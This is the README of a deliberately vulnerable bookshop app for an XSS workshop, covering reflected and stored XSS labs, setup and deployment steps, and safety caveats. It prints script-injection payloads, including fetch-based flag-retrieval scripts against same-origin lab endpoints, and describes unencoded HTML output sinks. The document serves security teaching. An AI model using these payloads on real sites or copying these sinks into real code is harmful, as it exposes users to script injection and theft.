# Paper & Quill — SecuriNets XSS Labs

A deliberately vulnerable, isolated bookshop application for a controlled SecuriNets workshop. It now contains two separate exercises:

- **Lab 01 — Reflected XSS:** the `/search?q=` parameter is reflected into an HTML heading without output encoding.
- **Lab 02 — Stored XSS:** reader notes submitted on `/community` are saved server-side and rendered as HTML on later visits.

## Run locally

Requirements: Node.js 20+

```bash
npm install
SESSION_SECRET="replace-this-with-a-long-random-secret" npm start
```

Open http://localhost:3000.

## Lab 01 — Reflected XSS

Go to **Search the shelves** and submit a normal search term. Observe that it is reflected in the results heading. Then test HTML interpretation and JavaScript execution with a harmless proof of concept:

```html
<script>alert(document.domain)</script>
```

The intended flag retrieval payload is:

```html
<script>
fetch('/challenge/flag', {
  method: 'POST',
  headers: { 'X-Lab-Token': window.__LAB_TOKEN }
})
.then(r => r.text())
.then(flag => alert(flag));
</script>
```

## Lab 02 — Stored XSS

Go to **Reader notes** in the navigation (or open `/community`). Submit a harmless note first and observe that it appears in **On the bookshelf**. Refresh the page: the note is loaded from server-side storage and rendered again.

Next, submit this harmless JavaScript-execution proof of concept as the note body:

```html
<script>alert('Stored XSS on ' + document.domain)</script>
```

After submission, the application redirects back to `/community`. The note is loaded from storage and the script executes during page rendering. Refresh the page to confirm it remains stored and executes again.

The intended flag retrieval payload is:

```html
<script>
fetch('/challenge/stored/flag', {
  method: 'POST',
  headers: { 'X-Lab-Token': window.__LAB_TOKEN }
})
.then(r => r.text())
.then(flag => alert(flag));
</script>
```

Submit this as a reader note. The stored note is rendered on the redirected page, executes in the bookstore origin, and retrieves the stored-XSS lab flag. A normal direct `GET /challenge/stored/flag` is rejected.

### Storage and participant isolation

Reader notes are persisted in a JSON file and scoped to the participant's server-side session. This keeps one participant's stored payload from automatically triggering in every other participant's browser. Each participant can verify persistence by refreshing their own reading-room page. The default storage directory is `./data`. This lightweight workshop version uses Express's in-memory session store, so restarting/redeploying the service resets active sessions; participants should complete the exercise in one running workshop session.

## Railway deployment

1. Push this project to the GitHub repository connected to Railway.
2. Railway detects the included Dockerfile and builds the service.
3. Set `SESSION_SECRET` to a long random value.
4. Optionally attach a Railway Volume mounted at `/data` and set `DATA_DIR=/data` for note persistence across deployments.
5. In the service's Settings → Networking, generate a public domain.
6. Test the public domain and `/health`.

## Important security notes

- This application intentionally contains two unsafe HTML output sinks. Do not reuse these patterns in production.
- Use only in an isolated training environment. Do not connect real accounts, production services, customer data, or credentials.
- The challenge token is intentionally available to same-origin JavaScript so the XSS proof can retrieve the lab flag. It is a teaching mechanic, not a robust anti-cheat boundary: browser DevTools can inspect page state and reproduce requests.
- Session storage uses Express's default in-memory store, suitable only for a small single-replica demonstration. Use a persistent session store for a multi-replica deployment.
- The reader-note JSON file is a simple lab store, not a production database. Limit access to the training URL and reset/replace the deployment after the workshop.
